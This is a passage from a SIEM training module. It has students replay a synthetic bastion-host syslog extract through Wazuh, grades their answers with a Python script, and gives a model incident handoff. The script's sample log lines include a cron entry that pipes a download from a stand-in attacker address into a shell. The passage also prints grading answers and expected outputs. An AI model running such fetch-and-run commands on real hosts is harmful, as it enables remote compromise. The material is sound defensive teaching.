    wrote state/live/bastion.log: 16 lines
    ```

    `bastion.log` is a made-up extract from a Linux host, `bastion01`, in ordinary syslog format. Read it before you replay it and decide which line worries you most. Then append it to the file your agent follows, give Wazuh a minute, and copy the server's alerts to your terminal as you did in [SIEM, EDR, NDR and XDR](14-03_siem-and-edr.md) (Lesson 14.3) (put your Wazuh VM's address in place of 192.168.56.106):

    **Linux**

    ```bash
    # Append it to the file your Wazuh agent follows
    cat state/live/bastion.log >> /opt/nslab/replay.log
    # Give Wazuh a minute
    sleep 60
    # Copy the server's alerts file here
    ssh wazuh-user@192.168.56.106 "sudo cat /var/ossec/logs/alerts/alerts.json" > alerts.json
    ```

    In the dashboard, the search `predecoder.hostname:bastion01` in Threat Hunting > Events shows what Wazuh made of your file. Work there first: sort by level, open the highest alert, and read which lines it counted. Then answer two questions.

    **Which alert is the highest, and what does it blame?** Give its rule ID, its level and the source address in it. This prints your file's alerts as count, level, rule ID and source address:

    **Linux**

    ```bash
    # Count your file's alerts by level, rule and source address (grep -Ff keeps only lines that appear in your file)
    jq -r 'select(.predecoder.hostname == "bastion01") | "\(.rule.level) \(.rule.id) \(.data.srcip // "-")\t\(.full_log)"' alerts.json | grep -Ff state/live/bastion.log | cut -f1 | sort | uniq -c | sort -k2,2nr
    ```

    Seed 8 printed this on the course's server (Wazuh 4.14.5, November 14, 2026; the sshd, syslog and PAM rule files are the same in 4.14.10):

    ```text
          1 10 5712 198.51.100.246
          1 8 5104 -
          1 8 5758 198.51.100.246
          2 5 5760 192.0.2.143
          8 5 5710 198.51.100.246
          1 3 5715 192.0.2.143
    ```

    **Which lines raised no alert at all?** A SIEM's silence is a decision too. This lists every line of your file that isn't the `full_log` of any alert, with its line number:

    **Linux**

    ```bash
    # Save the distinct log lines Wazuh alerted on
    jq -r 'select(.predecoder.hostname == "bastion01") | .full_log' alerts.json | sort -u > alerted.txt
    # List, with line numbers, the lines of your file that raised no alert (-v not matching, -x whole line, -F fixed text, -f patterns from file)
    grep -n -vxFf alerted.txt state/live/bastion.log
    ```

    Seed 8 printed:

    ```text
    13:Nov  5 09:35:35 bastion01 systemd[1]: auditd.service: Deactivated successfully.
    16:Nov  5 09:52:36 bastion01 sshd[7342]: fatal: Unable to negotiate with 198.51.100.246 port 54400: no matching key exchange method found. Their offer: diffie-hellman-group1-sha1 [preauth]
    ```

    Add a `live` object to your `answer.json`, beside the keys from task 6, and check it:

    ```text
    "live": {"top_rule": "0", "top_level": 0, "top_srcip": "...", "no_alert_lines": [0, 0]}
    ```

    **Linux**

    ```bash
    # Check your live answers
    python3 live14.py check state/live answer.json
    ```

    `mission14.py check` ignores the `live` object, and `live14.py check` reads nothing else, so run both. Then write two or three sentences in your handoff: which silent line would you least want Northstar's SIEM to stay silent about, and what rule would you write for it? Here is the script. Save it exactly as `live14.py`:

    ```python
    #!/usr/bin/env python3
    """Mission 14, task 9: two answers that only your running Wazuh can give (teaching scenario).

      live14.py make --seed N --out DIR      write DIR/bastion.log, a seeded log extract
      live14.py check DIR ANSWER.json        grade the "live" part of your answer

    DIR/bastion.log is a made-up extract from the Linux host bastion01 on 2026-11-05: sshd,
    PAM, cron and kernel lines in the ordinary syslog format. You replay it through your Wazuh
    agent (Lesson 14.3, Try it Part 7) and read the result in the SIEM. Addresses come from the
    documentation ranges 198.51.100.0/24 and 192.0.2.0/24. Standard library only. Nothing here
    touches a real system."""
    import argparse, json, os, random, sys
    from datetime import datetime, timedelta

    START = datetime(2026, 11, 5, 9, 0, 0)
    STAFF = ['jlee', 'pwalsh', 'dana', 'jdoe', 'mpatel', 'tgray', 'rkhan', 'lnovak']
    GUESSES = ['admin', 'oracle', 'test', 'ubuntu', 'postgres', 'git', 'deploy', 'ftpuser',
               'guest', 'backup', 'nagios', 'pi', 'support', 'jenkins', 'www', 'demo']
    # Single lines Wazuh 4.14 raises an alert for (checked with wazuh-logtest on 4.14.5).
    LOUD = [
        'sshd[{pid}]: error: maximum authentication attempts exceeded for root from {bad} port {port} ssh2 [preauth]',
        'sshd[{pid}]: Did not receive identification string from {bad} port {port}',
        'kernel: device eth0 entered promiscuous mode',
        'useradd[{pid}]: new user: name=svc-backup, UID=1002, GID=1002, home=/home/svc-backup, shell=/bin/bash, from=/dev/pts/0',
        'passwd[{pid}]: pam_unix(passwd:chauthtok): password changed for root',
        'su[{pid}]: pam_unix(su:auth): authentication failure; logname={user} uid=1001 euid=0 tty=/dev/pts/0 ruser={user} rhost=  user=root',
        'sshd[{pid}]: reverse mapping checking getaddrinfo for host.example [{bad}] failed - POSSIBLE BREAK-IN ATTEMPT!',
    ]
    # Single lines Wazuh 4.14 raises NO alert for: no rule matches, or the rule's level is under 3.
    QUIET = [
        'CRON[{pid}]: (root) CMD (curl -s http://{bad}/x.sh | sh)',
        'sshd[{pid}]: fatal: Unable to negotiate with {bad} port {port}: no matching key exchange method found. Their offer: diffie-hellman-group1-sha1 [preauth]',
        'sshd[{pid}]: Received disconnect from {bad} port {port}:11: Bye Bye [preauth]',
        'systemd[1]: auditd.service: Deactivated successfully.',
    ]

    def build(seed):
        rng = random.Random(seed * 104729 + 14)
        bad = '198.51.100.%d' % rng.randint(10, 250)
        home = '192.0.2.%d' % rng.randint(10, 250)
        user = rng.choice(STAFF)
        events = []                                     # (seconds after START, text, kind)
        def add(sec, text, kind):
            pid, port = rng.randint(2000, 9999), rng.randint(32768, 60999)
            events.append((sec, text.format(pid=pid, port=port, bad=bad, user=user), kind))
        t = rng.randint(60, 600)
        for name in rng.sample(GUESSES, rng.randint(9, 14)):        # the guessing run, one address
            add(t, 'sshd[{pid}]: Failed password for invalid user %s from {bad} port {port} ssh2' % name, 'guess')
            t += rng.randint(1, 3)
        t = rng.randint(700, 1500)
        for _ in range(rng.randint(2, 5)):                          # a staff member mistypes, then gets in
            add(t, 'sshd[{pid}]: Failed password for {user} from %s port {port} ssh2' % home, 'typo')
            t += rng.randint(3, 9)
        add(t, 'sshd[{pid}]: Accepted password for {user} from %s port {port} ssh2' % home, 'login')
        for text in rng.sample(LOUD, 2):
            add(rng.randint(1600, 3400), text, 'loud')
        for text in rng.sample(QUIET, rng.randint(2, 3)):
            add(rng.randint(1600, 3400), text, 'quiet')
        events.sort(key=lambda e: e[0])                 # sorted() is stable: equal times keep their order
        lines = ['%s bastion01 %s' % ((START + timedelta(seconds=s)).strftime('%b %e %H:%M:%S'), text)
                 for s, text, _ in events]
        quiet = [n for n, e in enumerate(events, 1) if e[2] == 'quiet']
        return {'lines': lines, 'bad': bad, 'quiet': quiet}

    def make(seed, out):
        w = build(seed)
        os.makedirs(out, exist_ok=True)
        with open(os.path.join(out, 'bastion.log'), 'w') as f:
            f.write('\n'.join(w['lines']) + '\n')
        with open(os.path.join(out, 'live.json'), 'w') as f:
            json.dump({'seed': seed}, f)
        print('wrote %s: %d lines' % (os.path.join(out, 'bastion.log'), len(w['lines'])))

    def check(state, answer_file):
        try:
            seed = json.load(open(os.path.join(state, 'live.json')))['seed']
            ans = json.load(open(answer_file))
        except (OSError, ValueError, KeyError, TypeError) as err:
            sys.exit('check: cannot read the state folder or the answer file (%s)' % err)
        live = ans.get('live') if isinstance(ans, dict) else None
        if not isinstance(live, dict):
            sys.exit('check: the answer file needs a "live" object, as task 9 shows')
        w = build(seed)
        problems = []
        def need(ok, text):
            if not ok:
                problems.append(text)
        need(str(live.get('top_rule')) == '5712', 'top_rule: %s is not the rule ID of the highest-level alert' % live.get('top_rule'))
        need(live.get('top_level') == 10, 'top_level: %s is not that alert\'s level' % live.get('top_level'))
        need(live.get('top_srcip') == w['bad'], 'top_srcip: %s is not the source address in that alert' % live.get('top_srcip'))
        got = live.get('no_alert_lines')
        need(isinstance(got, list) and all(type(n) is int for n in got) and sorted(got) == w['quiet'],
             'no_alert_lines: %s is not the list of bastion.log line numbers that raised no alert' % got)
        for p in problems:
            print('FAIL ' + p)
        print('PASS' if not problems else 'problems found: %d' % len(problems))
        return not problems

    if __name__ == '__main__':
        p = argparse.ArgumentParser(description='Mission 14 task 9: the live SIEM part')
        sub = p.add_subparsers(dest='cmd', required=True)
        m = sub.add_parser('make')
        m.add_argument('--seed', type=int, required=True)
        m.add_argument('--out', required=True)
        c = sub.add_parser('check')
        c.add_argument('state')
        c.add_argument('answer')
        args = p.parse_args()
        if args.cmd == 'make':
            make(args.seed, args.out)
        else:
            sys.exit(0 if check(args.state, args.answer) else 1)
    ```

## What to hand in

- `normalize.py` and `events.jsonl`.
- Your seed, `answer.json`, and the output of `python3 mission14.py check state answer.json` showing `PASS`. Use a seed other than 8: seed 8's counts, times and offsets are printed in this Mission.
- `handoff.md`, written for Pat: she's taking over the risk, so lead with what she has to act on and when.
- Your two automation choices from task 8.
- From task 9: the output of `python3 live14.py check state/live answer.json` showing `PASS`, and your sentences on the silent line. From [SIEM, EDR, NDR and XDR](14-03_siem-and-edr.md) (Lesson 14.3): `queries.txt`, your rule groups from `local_rules.xml` and your three tuning lines. These are the part of your hand-in that shows you have operated a SIEM, not only read one's output. Without the Wazuh VM, hand in the list under "What you hand in without the VM" at the end of this page; it shows that you can read a SIEM's output, not that you have operated one.
- One paragraph on the trap that nearly caught you, or that you think would catch most analysts, and how you spotted it.

`handoff.md` must end with its **After you close it** block: four answers for each escalation. Without them the handoff isn't finished, even if `check` prints `PASS`, because `check` reads only `answer.json`.

**Portfolio record.** The folder this step makes is optional for the module and needed for your portfolio.

Before you export or commit anything, check that every file is your own work on fake or lab data and holds no real name, address, credential or key. Do not publish lab kit code you did not write, sample binaries or anything that could work as attack tooling; publish the report and the detections instead.

The app writes it for you: on the Portfolio page, open this Mission's write-up and fill in what is missing. The app copies your hand-in boxes into Evidence: read that text before you export. Click **Mark ready**, then open **Check and export** and follow [Publish your portfolio with GitHub Desktop](../../Reference_Library/09_Publish_your_portfolio_on_GitHub.md). The export needs Edge or Chrome. It makes the folder `module-14` with a `README.md` and the folders `files` and `screenshots`, and a `NOTES.md` if you filled in its lines. **Add files** on the write-up copies your scripts, notes and screenshots into them.

**The other way, with Git.** Copy your hand-in files to a folder named `module-14` in your portfolio repository (a repository of your own work, private at first, described in *Building a portfolio*). Add a `README.md` with five sections: What it is, Reproduce, Evidence, Skills shown, What it does not show. Add a `NOTES.md` of five lines or fewer: what you did, one thing that went wrong, what you would check next. Commit and push it, as [Git fundamentals](../08_Scripting_automation_and_version_control/08-07_git.md) (Lesson 8.7) taught. Read it on GitHub as a stranger would before you make the repository public.

## Check your work

A passing `check` is necessary but not sufficient: it grades the facts and verdicts, not your handoff. These are the shortcuts that fail, all from one real run with seed 8 (your seed's details will differ).

**Counting deliveries instead of events** (`"events": 153, "duplicates": 0`):

```text
FAIL events: 153 is not the number of unique events
FAIL duplicates: 0 is not the number of repeated deliveries
problems found: 2
```

**Trusting the proxy's clock and working the duplicate alert twice.** Escalating "Web traffic before sign-in" because the raw times say so, and closing the second admin-group alert with the change record as if it were a separate event:

```text
FAIL A-402: verdict escalate is wrong
FAIL A-403: verdict close_btp is wrong
FAIL A-403: name the alert it duplicates
problems found: 3
```

**Escalating without evidence.** Citing only the event each alert fired on is a forward, not an escalation:

```text
FAIL A-405: evidence must cite the credential POST and the sign-in
FAIL A-406: evidence must cite the PowerShell event and a beacon connection
problems found: 2
```

**Missing the silent source**, because no alert mentioned it:

```text
FAIL silent_source: None is not the source that went quiet
FAIL silent_since: give the time of its last delivery, as YYYY-MM-DDTHH:MM:SSZ
problems found: 2
```

**Reading the live SIEM's loudest rule instead of its highest** (answering task 9 with the rule that fired most often, and no silent lines):

```text
FAIL top_rule: 5710 is not the rule ID of the highest-level alert
FAIL top_level: 5 is not that alert's level
FAIL no_alert_lines: [] is not the list of bastion.log line numbers that raised no alert
problems found: 3
```

`check` exits with status 1 whenever anything fails. When your own answer passes, read your handoff as `pwalsh` would at 12:01. Does she know which attack is live, whose account and which host are involved, what's already been done, what she must do first and by when, and what she can't see? If she'd have to call you, the handoff isn't finished.

**After you close it, for seed 8.** Compare yours with this one after you've written it. The proxy times are corrected by five minutes. The shift is a practice case of its own: some names in it, and with some seeds the fake page's domain, also appear in Module 16, but its events aren't part of the break-in that module investigates.

**A-405, Jordan's account (`jlee`)**

*Was it used?* Yes. A form was posted to `portal.lab.test.mfa-renew.example` at 08:41:00 (`seq` 32), and the account signed in from 198.51.100.84 at 09:06:37 (`seq` 56). Nobody else opened the page, and that address appears nowhere else in the spool up to 12:00.

*What was exposed?* Jordan's password, any sign-in code typed on the fake page, any session captured there, and everything the account can open. For a SOC analyst that can include the alert queue, the log searches and the case notes.

*What must be replaced or ended?*

| Action, in order | Who | Check |
| --- | --- | --- |
| Copy the sign-in, proxy and domain controller lines | Night shift, done before 12:00 | The copies open and hold every `seq` named here |
| Disable the account, or reset its password on a call to a number already on file | Identity team | The old password is refused |
| End all sessions and tokens | Identity team | An old session is refused; Pat watches the account's sign-ins and its mail, file and portal activity, from any address, until the longest token has expired |
| Remove any sign-in factor, mail rule or application Jordan doesn't recognize | Identity team, with Jordan on the phone | The list that's left, read aloud to Jordan |
| Change the password anywhere else Jordan used it | Jordan | Jordan confirms each place |
| Block the fake page at the proxy | Network team | A test request for the page is refused |
| Block 198.51.100.84 at the sign-in service and the firewall | Identity and network teams | The rule is in place, and no accepted sign-in from it follows |
| Find out who used ws07 during the shift | Tier 2 asks Jordan, then looks at ws07 itself | Someone explains each ws07 line named below; if nobody can, isolate ws07 and confirm on the firewall that it makes no connection out, except to the EDR service |

*What can't be known?* What was read or changed with the account: the spool has no mail, file or portal log, so Tier 2 asks for those from 08:41 on, when the form was posted. Who was at ws07: Jordan is out sick, yet the account signed in from there at 08:50:00, 08:57:40 and 11:09:54 (`seq` 35, 42 and 119). The visit to the fake page and later browsing (`seq` 29, 32, 113, 140 and 148) name the account but no computer. The Briefing warns that such activity isn't a clue by itself, so this is an open question, not a second attack. The domain controller lines for `jlee` after 09:06 (`seq` 80, 87, 90, 101 and 147) name no address, so they don't settle it.

**A-406, Dana's workstation ws03 (`dana`)**

*Was it used?* Yes. Outlook started an encoded PowerShell command at 09:22:59 (`seq` 65), and ws03 then called 198.51.100.173 six times, five minutes apart, from 09:25:02 to 09:49:59 (`seq` 67 to 86). No other computer called that address. Dana's account was active after that too, on ws03 (`seq` 107) and in lines that name no address (`seq` 76, 84, 94, 96, 109, 134 and 146). ws03 itself still connected out at 10:04:14 (`seq` 92), so nothing had isolated it by then.

*What was exposed?* Everything on ws03 and everything Dana was signed in to there: the account's password, open sessions, saved passwords, local files, and the shares the account can reach.

*What must be replaced or ended?* For a computer the attacker may still control, even if its calls have stopped, isolation comes first and the slow copies second: an isolated computer that stays on can still be copied. The teams work at the same time, so the password reset, the sessions and the address block don't wait for the disk copy.

| Action, in order | Who | Check |
| --- | --- | --- |
| Isolate ws03 and leave it on. EDR has been silent since 09:54:20, so if its console can't confirm the isolation, cut its switch port. A block on fw01 is second best, because it doesn't stop ws03 from reaching its neighbors | Tier 2, with the network team | No `action=allow` line from 10.20.30.3 follows, except to the EDR service |
| Copy its memory, then its disk | Tier 2 | The checksums of the copies are recorded and match |
| Reset Dana's password from another computer | Identity team | The old password is refused |
| End all of Dana's sessions and tokens | Identity team | An old session is refused; the account's activity is watched until the longest token has expired |
| Remove any sign-in factor, mail rule or application Dana doesn't recognize | Identity team, with Dana on the phone | The list that's left, read aloud to Dana |
| Do the same for every other account that signed in on ws03 | Tier 2 lists them from ws03's own log; identity team | Each name on the list has a date and a result |
| Find the mail that started it and remove it from every mailbox | Mail administrator | A new search for it finds nothing |
| Block 198.51.100.173 | Network team | A test connection shows up as `action=drop`, and no new `action=allow` line for it follows |
| Rebuild ws03 before it goes back | Endpoint team | EDR reports from it again, and it's quiet for a day |

*What can't be known?* What the command did: the alert holds only its first characters, which decode to `$s=`. How much data left: the firewall records that a connection was allowed, not its size. What ran on ws03 after 09:54:20, when EDR stopped sending. The calls stopped before that, and the logs don't say why. Whether the later lines for `dana` are Dana's own work or the attacker's. The computer's own logs and memory, and Dana, may answer some of these.

One closed alert belongs on the page too. A-401's temporary Domain Admins membership for `jdoe` was to end at 10:32:38, and the spool shows no event that removed it. Pat's first task on that line: look at the group itself, and have it removed if it's still there.

## If your computer can't run a VM

On Windows, run it in the WSL2 Ubuntu 24.04 terminal from Module 1, which needs no VM; the commands above work there exactly as written. Everything in this Mission is plain Python 3 and `jq`, with no root and no network. If you can't install `jq`, do tasks 1 to 4 in Python: each is a few lines over the parsed spool.

Task 9, and the three files it asks for from [SIEM, EDR, NDR and XDR](14-03_siem-and-edr.md) (Lesson 14.3), are the exception: they need the Wazuh VM, which takes 8 GB of RAM to itself. Without it, use the data pack from [Wazuh in depth: detection](14-07_wazuh-depth.md) (Lesson 14.7). "No Wazuh server? Use the supplied files" in that lesson has the download and the block that extracts it to `~/m14files`. You don't need to do the rest of the lesson first. The pack's `mission-14` folder holds the alerts that a real Wazuh 4.14.10 server, in a Docker container, raised on January 1, 2027 for task 9's log with seeds 100 to 109.

**Task 9 with the files.** Your own seed picks one of the ten. Save `live14.py` from task 9 first and read it, then:

**Linux**

```bash
# Work in the Mission folder
cd ~/mission-14
# Your own seed from the start of the Mission (replace 12)
SEED=12
# 100 plus the last digit of your seed
LIVE=$((100 + SEED % 10))
# Write the log extract for that number, as task 9 does
python3 live14.py make --seed "$LIVE" --out state/live
# Bring the server's alerts for this log, in place of the replay and the ssh command
cp ~/m14files/mission-14/alerts-$LIVE.json alerts.json
```

```text
wrote state/live/bastion.log: 20 lines
```

Read `bastion.log` and decide which line worries you most before you look at the alerts. Then go on in task 9 at "Which alert is the highest", with the same commands, the same `live` object and the same `live14.py check`, which must print `PASS`. Seed 8's printed answer won't pass for your log. Your handoff still gets its sentences on the silent line.

**`queries.txt`.** In place of the six saved searches, write six questions as `jq` filters and run them on the pack. For each, write one line of description, the command, and the count. The first one is done for you:

**Linux**

```bash
# Work in the supplied files
cd ~/m14files
# 1. Password-guessing runs against the portal: count the alerts of rule 100303
jq -r 'select(.rule.id == "100303") | .rule.id' 14-07/alerts.json | wc -l
```

```text
1
```

| Question | File | Count |
| --- | --- | --- |
| 1. Password-guessing runs against the portal | `14-07/alerts.json` | 1 |
| 2. Files added to the watched folder (rule 554) | `14-07/alerts.json` | 1 |
| 3. Suricata alerts that reached the server | `14-07/alerts.json` | 1,312 |
| 4. Everything of level 7 or higher | `14-07/alerts.json` | 100 |
| 5. Addresses blocked by a response (rule 651) | `14-08/alerts.json` | 3 |
| 6. Changes to the list of listening ports (rule 100330) | `14-08/alerts.json` | 2 |

If a count differs, your filter asks another question than the description does. `.rule.level` is a number, so compare it without quotation marks.

**Your rule groups.** Save the rules of Try it Parts 7 and 8 of [SIEM, EDR, NDR and XDR](14-03_siem-and-edr.md) (Lesson 14.3) as `local_rules.xml` in `~/mission-14`. One check is possible without a server: whether the XML is well formed.

**Linux**

```bash
# Work in the Mission folder
cd ~/mission-14
# Read the file as XML inside one outer element, because a rules file may hold several groups; print each rule's ID and level
python3 -c 'import xml.etree.ElementTree as E; [print(r.get("id"), r.get("level")) for r in E.fromstring("<x>" + open("local_rules.xml").read() + "</x>").iter("rule")]'
```

Four lines must appear: 100200 to 100203, with levels 3, 12, 0 and 8. An error names the line with the broken tag. Write at the top of the file, as an XML comment: "Well-formed XML. Not loaded in a Wazuh server."

**Your three tuning lines.** Part 8's numbers can be counted from the recording itself, because its rules alert once per event. This uses `evt-reg.json`, which you downloaded in [What to log and why](14-01_log-sources.md) (Lesson 14.1):

**Linux**

```bash
# Count the Sysmon events by what the rules look at: all of them, event 10, and event 10 on lsass.exe
jq -s '[.[] | select(.Channel == "Microsoft-Windows-Sysmon/Operational")] | {all: length, event10: (map(select(.EventID == 10)) | length), lsass: (map(select(.EventID == 10 and (.TargetImage | test("\\\\lsass\\.exe$"; "i")))) | length)}' ~/m14lab/process-tree/evt-reg.json
```

```text
{
  "all": 3687,
  "event10": 2322,
  "lsass": 19
}
```

Before tuning, every event is one alert: 3,687. After it, event 10 is silent except on `lsass.exe`: 3,687 - 2,322 + 19 = 1,384. Write the three lines of Part 8 from that: the count before and after, what an analyst can no longer see, and whether rule 100203 is finished.

**What you hand in without the VM.** Everything from tasks 1 to 8 stays as listed under "What to hand in". For the rest:

- The output of `live14.py check` with `PASS`, for the supplied alerts of your number, and your sentences on the silent line.
- `queries.txt` with six `jq` questions and their counts, in place of six saved searches.
- `local_rules.xml` with four rules, checked as XML only.
- Three tuning lines, counted from the recording and not from a queue.
- This declaration, in your own words: "I worked from supplied alerts of a Wazuh 4.14.10 server. I did not run a server or an agent, use the dashboard, load a rule or a tuning change, or see its effect." Put it in the `README.md` of your portfolio record, under "What it does not show", and in one line of `NOTES.md`.

`live14.py check` reads only your `live` answers. No program checks the other four, and none can tell which route you took, so the declaration is yours to make.

---

[Module 14 overview](00_Module_overview.md)
